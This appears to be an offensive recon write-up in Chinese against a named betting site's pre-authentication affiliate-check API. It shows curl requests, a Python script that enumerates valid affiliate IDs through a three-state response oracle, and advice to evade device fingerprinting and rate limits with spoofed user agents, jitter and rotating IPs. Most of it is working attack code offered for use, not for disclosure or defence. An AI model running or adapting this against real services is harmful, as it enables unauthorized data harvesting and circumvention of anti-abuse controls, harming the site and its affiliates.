# 12BET 主站 /api/Site/AffiliateCheck 代理编号存在性 oracle

## 一句话
主站预认证接口 `POST /api/Site/AffiliateCheck` 对 `affCode` 返回严格三态，可零成本批量枚举「真实存在的联盟代理编号」。该接口不要求会话、不要验证码、也不触发 iovation 设备指纹挑战（主站其他业务面通常会触发），是绕过反自动化设备面的一个低成本情报口。

## 前置条件
- 能直连/经代理访问目标主站（HTTPS 443）。
- 无需任何账号、Cookie、Token、验证码。
- 只需 `Content-Type: application/json` + 一个普通浏览器 UA（Chrome 桌面 UA 即可）。
- iovation / 设备指纹挑战**不**拦这个路径（实测未出现 device challenge 页）。

## 请求 / 命令

正向基线（已知存在的代理号）：
```
curl -sk -X POST 'https://TARGET/api/Site/AffiliateCheck' \
  -H 'Content-Type: application/json' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  --data '{"affCode":"10002"}'
```
→ 200 `{"data":0,"traceId":"...","errorCodePrefix":"me","errorCode":0,"message":""}`

阴性对照（存在的号段里随便挑一个不存在的）：
```
--data '{"affCode":"99999"}'
```
→ 200 `{"data":0,"errorCode":1145,"message":"Affiliate ID cant be found"}`

格式分支（非 5-20 位纯数字）：
```
--data '{"affCode":"AB123"}'
```
→ 200 `{"errorCode":1144,"message":"Affiliate ID allows 5-20 numeric only."}`

批量脚本（自带三态判读 + 限速 + 负控校准）：
```python
#!/usr/bin/env python3
import sys, json, time, re, urllib.request, random

BASE = <REDACTED>[1].rstrip('/')            # 例：https://TARGET
START = int(<REDACTED>[2]) if len(<REDACTED>) > 2 else 10000
END   = int(<REDACTED>[3]) if len(<REDACTED>) > 3 else 10020
URL   = BASE + '/api/Site/AffiliateCheck'
UA    = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
DELAY = 0.4                                # 视目标频控调整，≥0.3s 起

def probe(code, proxy=None):
    body = json.dumps({"affCode": str(code)}).encode()
    req = urllib.request.Request(URL, data=body, method='POST',
        headers={'Content-Type': 'application/json', 'User-Agent': UA})
    if proxy:
        req.set_proxy(proxy, 'http')
    with urllib.request.urlopen(req, timeout=20) as r:
        return <REDACTED>(r.read().decode('utf-8', 'replace'))

def verdict(j):
    ec = j.get('errorCode')
    msg = (j.get('message') or '')
    if ec == 0 and msg == '':
        return 'EXISTS'        # 存在
    if ec == 1145:
        return 'ABSENT'        # 语法合法但不存在
    if ec == 1144:
        return 'BADFORMAT'     # 非 5-20 位纯数字
    return 'OTHER(%s):%s' % (ec, msg)

# 0) 校准：本接口必须能区分三态，否则不成立
for c, want in (("AB123", 'BADFORMAT'), (str(10**9), 'ABSENT')):
    got = verdict(probe(c))
    print('[calib] %-8s -> %-10s expect %s %s' % (c, got, want, 'OK' if got == want else 'FAIL'))
    time.sleep(DELAY)

# 1) 枚举
for n in range(START, END + 1):
    try:
        v = verdict(probe(n))
    except Exception as e:
        v = 'ERR:%s' % e
    if v == 'EXISTS':
        print('[HIT] %d' % n)
    time.sleep(DELAY + random.random() * 0.3)
```

## 判据（三态互斥）
| 响应 | 含义 |
|---|---|
| `errorCode == 0` 且 `message == ""` | 代理编号**存在**（真实联盟代理） |
| `errorCode == 1145` `Affiliate ID cant be found` | 语法合法但**不存在**（阴性） |
| `errorCode == 1144` `Affiliate ID allows 5-20 numeric only.` | 格式不合法（保证 1145 与 0 的语义不被格式错误污染） |

三态互斥 + 多次复现一致 ⇒ 可当严格存在性 oracle 用。枚举结果可作为联盟体系真实代理清单 / 邀请链路种子（真实代理号→推广链接模板→代理站点/后台面）。

## 失败 / 误判的常见原因
- **返回 HTML / 设备挑战页而非 JSON**：说明该路径被 iovation/风控升级，或换了入口域名；先用浏览器 UA 打首页确认站点形态，必要时换出口 IP。
- **恒返回 1145**：affCode 格式不对（必须 5-20 位纯数字，别带前缀字母/连字符）或目标确实没有该号段数据。
- **恒返回 1144**：传了非数字（脚本里 `str(n)` 正常不会）；或字段名写错（应为 `affCode`，大小写敏感）。
- **errorCode 0 但 message 非空**：不是命中，按 OTHER 处理，别当 EXISTS。
- **频控/封 IP**：间隔太短会被 429/挑战，降到 ≥1s 或轮换出口。
- 只证明「编号存在」，不代表该代理有可提现资产；后续还需走推广链接/代理后台面确认价值。